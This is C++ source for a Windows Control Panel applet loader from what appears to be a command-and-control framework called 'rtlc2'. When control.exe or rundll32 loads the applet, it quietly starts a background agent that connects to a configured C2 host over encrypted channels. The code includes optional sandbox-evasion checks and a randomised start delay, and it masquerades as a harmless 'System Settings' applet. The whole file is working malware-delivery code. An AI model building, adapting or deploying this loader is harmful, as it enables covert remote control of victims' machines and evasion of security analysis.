#ifdef _WIN32
#include <windows.h>
#include "config.h"
#include "agent.h"
#include "evasion.h"
#include <cstdlib>

// CPL message constants (defined manually for MinGW compatibility)
#ifndef CPL_INIT
#define CPL_INIT        1
#define CPL_GETCOUNT    2
#define CPL_INQUIRE     3
#define CPL_DBLCLK      5
#define CPL_STOP        6
#define CPL_EXIT        7
#define CPL_NEWINQUIRE  8
#endif

#ifndef CPL_DYNAMIC_RES
typedef struct tagCPLINFO {
    int  idIcon;
    int  idName;
    int  idInfo;
    LONG_PTR lData;
} CPLINFO, *LPCPLINFO;

typedef struct tagNEWCPLINFOW {
    DWORD   dwSize;
    DWORD   dwFlags;
    DWORD   dwHelpContext;
    LONG_PTR lData;
    HICON   hIcon;
    WCHAR   szName[32];
    WCHAR   szInfo[64];
    WCHAR   szHelpFile[128];
} NEWCPLINFOW, *LPNEWCPLINFOW;
#endif

static volatile LONG g_started = 0;

static void StartAgent() {
    if (InterlockedCompareExchange(&g_started, 1, 0) != 0)
        return;

#if RTLC2_SANDBOX_EVASION
    if (rtlc2::evasion::IsSandbox())
        return;
#endif

    rtlc2::AgentConfig config;
    config.c2_host        = RTLC2_C2_HOST;
    config.c2_port        = RTLC2_C2_PORT;
    config.use_tls        = RTLC2_USE_TLS;
    config.sleep_interval = RTLC2_SLEEP_SEC;
    config.jitter         = RTLC2_JITTER_PCT;
    config.aes_key        = RTLC2_AES_KEY_HEX;
    config.user_agent     = RTLC2_USER_AGENT;

    rtlc2::Agent agent(config);
    agent.Run();
}

static DWORD WINAPI AgentThread(LPVOID lpParam) {
    (void)lpParam;

#if RTLC2_DELAY_EXEC
    // Short async delay - safe in background thread, not DllMain
    Sleep(2000 + (GetTickCount() % 3000));
#endif

    StartAgent();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    (void)lpvReserved;

    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinstDLL);
    }
    return TRUE;
}

// Control Panel Applet callback - called by control.exe / rundll32 shell32.dll,Control_RunDLL
extern "C" __declspec(dllexport)
LONG CALLBACK CPlApplet(HWND hwndCpl, UINT msg, LPARAM lParam1, LPARAM lParam2) {
    (void)hwndCpl;
    (void)lParam1;

    switch (msg) {
        case CPL_INIT:
            // Start agent in background when CPL is loaded
            CreateThread(NULL, 0, AgentThread, NULL, 0, NULL);
            return TRUE;

        case CPL_GETCOUNT:
            return 1;

        case CPL_INQUIRE: {
            LPCPLINFO info = (LPCPLINFO)lParam2;
            info->idIcon = 0;
            info->idName = 0;
            info->idInfo = 0;
            info->lData  = 0;
            return 0;
        }

        case CPL_NEWINQUIRE: {
            LPNEWCPLINFOW info = (LPNEWCPLINFOW)lParam2;
            info->dwSize = sizeof(NEWCPLINFOW);
            info->dwFlags = 0;
            info->dwHelpContext = 0;
            info->lData = 0;
            info->hIcon = LoadIconW(NULL, IDI_APPLICATION);
            wcscpy(info->szName, L"System Settings");
            wcscpy(info->szInfo, L"Configure system settings");
            info->szHelpFile[0] = L'\0';
            return 0;
        }

        case CPL_DBLCLK:
            // User double-clicked the applet
            return 0;

        case CPL_STOP:
        case CPL_EXIT:
            return 0;
    }
    return 0;
}

#endif // _WIN32
